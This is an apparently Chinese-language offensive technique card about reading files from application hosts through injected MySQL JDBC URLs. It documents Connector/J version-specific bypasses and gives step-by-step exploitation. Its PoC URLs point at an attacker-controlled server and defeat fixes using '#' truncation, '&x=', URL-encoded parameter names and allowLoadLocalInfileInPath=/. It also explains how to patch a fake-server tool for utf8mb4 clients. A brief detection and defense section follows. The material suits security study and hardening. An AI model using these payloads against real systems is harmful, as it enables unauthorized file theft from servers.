---
id: web-java-component-jdbc-mysql-param-injection-version-bypass-local-infile-read
title: 'Connector/J 本地文件读取的版本差异矩阵：8.0.x 用 # 注释与参数名 URL 编码压过应用追加的 allowLoadLocalInfile=false，5.1.x 用 &x= 且仅值可编码，8.0.22+ 还多出 allowLoadLocalInfileInPath'
type: scenario
domain: web
path: web/java/component
technique: jdbc-mysql-param-injection-local-infile-version-bypass
aliases:
- JDBC MySQL 任意文件读取版本差异
- allowLoadLocalInfileInPath 8.0.22
- 5.1.x &x= 覆盖
- JDBC URL 注释符绕过
- Connector/J 参数编码差异
- mysql 探针攻击
tags:
- java
- jdbc
- mysql
- arbitrary-file-read
- local-infile
- filter-bypass
- url-encoding
- malicious-server
- datasource
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V787
  verified_at: '2026-11-14T22:41:08+08:00'
  notes: '16张图全部读取并对照：图01探针现状、图02/03数据源测试入口表单、图04/05 wireshark 0xFB LOCAL INFILE 请求 /etc/hosts（0b 00 00 01 fb...）、图06 NonRegisteringDriver.parseURL 赋值、图07 官方文档 allowLoadLocalInfileInPath Since 8.0.22 原文、图08/09 ConnectionUrlParser 正则 query 组与 #fragment 截断、图10 POST /acm/cmdb/ci/database/test.json 报错 maxAllowedPacket 值吞入 serverTimezone、图11 8.0.x processKeyValuePattern 对 key/value 均 decode、图12 5.1.x parseURL 仅 decode value、图13 fakeserver ValueError 45、图14 utf8=33、图15 utf8mb4=45、图16 flags.py 补 utf8mb4=0x2d。卡内矩阵、PoC 与原文一致。说明：5.1.x &x= 覆盖为原文实测结论、原文未给出驱动层完整解释，卡内已按『以目标版本实测为准』表述；affected_versions 原文无显式受影响区间（8.0.22 是 InPath 参数引入版本而非漏洞修复版本），未设置。dedup 现跑 verdict new，related 候选 DolphinScheduler CVE-2023-51770 cos0.889/DataEase CVE-2024-23328 0.884/AJ-Report 0.864 均为具体产品双层过滤或入口卡，本卡为 Connector/J 5.1.x/8.0.x 解析差异矩阵，非同链；dup-scan 无 pair。未验证点：未搭建环境复现。'
---

## 一句话结论

在「用户可控 JDBC URL → 恶意 MySQL 服务器 → LOAD DATA LOCAL INFILE 读应用主机文件」这条链上，Connector/J 的版本差异决定了修复绕过方式：8.0.x 驱动解析连接串时会去掉 `#` 之后的内容，payload 末尾加 `#` 即可把应用追加的 `&allowLoadLocalInfile=false&allowUrlInLocalInfile=false` 整体注释掉；5.1.x 不支持 `#` 但可用末尾 `&x=` 使追加的安全参数失效；黑名单若在 URL 解码前匹配，8.0.x 可对参数名和值同时 URL 编码绕过，5.1.x 只能编码参数值；此外 8.0.22+ 新增 `allowLoadLocalInfileInPath`（设为 `/` 即全盘），是针对旧修复方案的新利用面。

## 原理

- **前提链**（详见关联卡）：应用把用户可控 jdbcUrl 交给驱动建连；攻击者指向自己的 MySQL 服务器并开启 `allowLoadLocalInfile=true`（必要）与 `allowUrlInLocalInfile=true`（免目录限制）；服务端下发 0xFB LOCAL INFILE 请求，客户端读取应用主机文件回传；`maxAllowedPacket` 调大可传更大文件。
- **修复惯用写法带来的两个绕过面**：一是应用在用户 URL 后拼接安全参数（`&serverTimezone=...&allowLoadLocalInfile=false&allowUrlInLocalInfile=false`），二是在网关/代码里对 URL 做 `contains` 黑名单。两类修复都依赖驱动对连接串的解析行为，而解析行为在 5.1.x 与 8.0.x 之间不同。
- **注释符差异**：8.0.x 的 `ConnectionUrlParser`/driver 解析 connectionString 最后一步用正则把 `#` 及其后内容当作 fragment 去掉，所以 payload 末尾 `#` 能让后拼接的安全参数消失；5.1.x 不把 `#` 当注释，原文实测在 payload 末尾加 `&x=` 后追加的安全参数不再生效（5.x 对尾部/重复参数的处理与 8.0 不同，以目标版本实测为准）。
- **参数名/值编码差异**：8.0.x 在匹配参数前先 `URLDecoder.decode` 参数键与值（`ConnectionUrlParser#processKeyValuePattern`），因此 `allowUrlInLocalInfil%65=%74%72%75%65` 能通过「解码前 contains」的黑名单并最终生效；5.1.x 仅参数值被 URL 解码、参数名不能编码，黑名单校验键名时 5.x 无法绕过。结论：黑名单必须先解码再匹配，且键值都要查。
- **8.0.22+ 的 allowLoadLocalInfileInPath**：官方文档标注 Since Version 8.0.22，语义是只允许加载指定目录（含子目录）下的文件，相对路径或指向路径外的符号链接被禁止；把它设为 `/` 就把「仅允许某目录」的修复方案重新放开为全盘可读。只修复了 `allowLoadLocalInfile`/`allowUrlInLocalInfile` 两个旧参数的黑名单会漏掉它。
- **伪服务端字符集差异**：新版驱动默认 utf8mb4，登录包字符集 flag 为 45（0x2d），utf8 为 33（0x21）；MySQL_Fake_Server 类脚本未在 `flags.py` 的 `CharacterSet` 枚举中定义 utf8mb4 时会抛 `ValueError: 45 is not a valid CharacterSet`，需要补 `utf8mb4 = 0x2d` 才能与 8.0.x 客户端完成握手。

## 触发条件

- 应用存在用户可控 JDBC URL（数据源配置/连接测试/探针），且应用主机可出网连到攻击者伪装的 MySQL 服务器。
- 目标驱动版本为 Connector/J 5.1.x 或 8.0.x，参数注入点未被预定义 Properties 强制覆盖。
- 修复方只做了「URL 后拼接安全参数」或「解码前 contains 黑名单」中的一种（本卡针对的正是这类修复的绕过）。

## 利用步骤

1. 判断驱动与修复形态：从报错、连接指纹（握手字符集/版本）或用不同 payload 探测，确认是 5.1.x 还是 8.0.x、应用是否在 URL 后追加安全参数、是否有黑名单。
2. 部署恶意 MySQL 服务器（如 MySQL_Fake_Server），utf8mb4 客户端先补 `flags.py` 的 `utf8mb4 = 0x2d`，把待读路径加入队列。
3. 按矩阵构造 jdbcUrl：
   - 无任何修复：`?allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360`（8.0.22+ 可再加 `&allowLoadLocalInfileInPath=/`）；
   - 应用追加安全参数：8.0.x 末尾 `#`；5.1.x 末尾 `&x=`；
   - 解码前黑名单：8.0.x 编码键和值；5.1.x 只编码值。
4. 在目标功能点提交 URL 触发连接，服务端下发 LOCAL INFILE 请求，回传文件落到伪服务器目录。
5. 失败排查：字符集 flag 45 未定义、包大小被 maxAllowedPacket 截断、URL 中 `#` 被前端/网关截断（需编码放入请求体）。

## PoC

```text
# 应用在 URL 后拼接 &serverTimezone=...&allowLoadLocalInfile=false&allowUrlInLocalInfile=false 时
# 8.0.x：末尾 # 注释掉追加部分
jdbc:mysql://attacker:3306/test?allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360#
# 5.1.x：末尾 &x=（原文实测可绕过）
jdbc:mysql://attacker:3306/test?allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360&x=

# 黑名单在 URL 解码前做 contains 时
# 8.0.x：参数名与值均可编码
jdbc:mysql://attacker:3306/test?maxAllowedPacket=655360&allowUrlInLocalInfil%65=%74%72%75%65
# 5.1.x：仅参数值可编码
jdbc:mysql://attacker:3306/test?maxAllowedPacket=655360&allowUrlInLocalInfile=%74%72%75%65

# 8.0.22+ 旧修复只拦两个旧参数时
jdbc:mysql://attacker:3306/test?allowLoadLocalInfileInPath=/&allowLoadLocalInfile=true&allowUrlInLocalInfile=true&maxAllowedPacket=655360
```

## 变体与关联

- 关联：[[web-java-component-aj-report-datasource-testconnection-jdbc-local-infile-read]]（完整基础链与具体入口，含 InPath 用法）；[[web-java-component-dataease-cve-2024-23328-jdbc-url-encoded-blacklist-bypass-local-infile-read]]（8.0.x 参数编码绕过黑名单的 CVE 实例）；[[web-java-component-dolphinscheduler-datasource-connect-jdbc-url-filter-bypass-file-read]]（编码键名 + `#` 截断追加参数的 CVE 实例）；[[defense-incident-response-mysql-rogue-server-local-infile-client-file-read]]（同一协议的反向蜜罐用法）；[[web-generic-sqli-mysql-load-data-infile-file-read]]（LOAD DATA 服务端/客户端方向辨析）。
- 变体：`allowLoadLocalInfileInPath` 指向业务常见目录（`/home/`、`D:/`）而非 `/`，提高隐蔽性。
- 边界：应用若用预定义 Properties 覆盖同名属性，URL 内参数全部失效；部分代理会改写 `#`/编码字符；5.1.x 行为以具体小版本实测为准。

## 检测与防御

- **根治**：代码内用 `Properties` 预置 `allowLoadLocalInfile=false`、`allowUrlInLocalInfile=false`、`allowLoadLocalInfileInPath=''` 后 `DriverManager.getConnection(url, properties)`（原文修复方案），使 URL 属性无法覆盖；数据源只允许白名单主机。
- 黑名单先 URL 解码再匹配，键与值都查，并覆盖 `allowLoadLocalInfileInPath`、`autoDeserialize` 等新老参数。
- 限制应用出网与数据库探针目标；升级 Connector/J 并保持默认安全值。
- 检测侧：关注数据源配置中出现 `allowLoadLocalInfile`/`allowUrlInLocalInfile`/`maxAllowedPacket` 及 `%` 编码键名的请求。
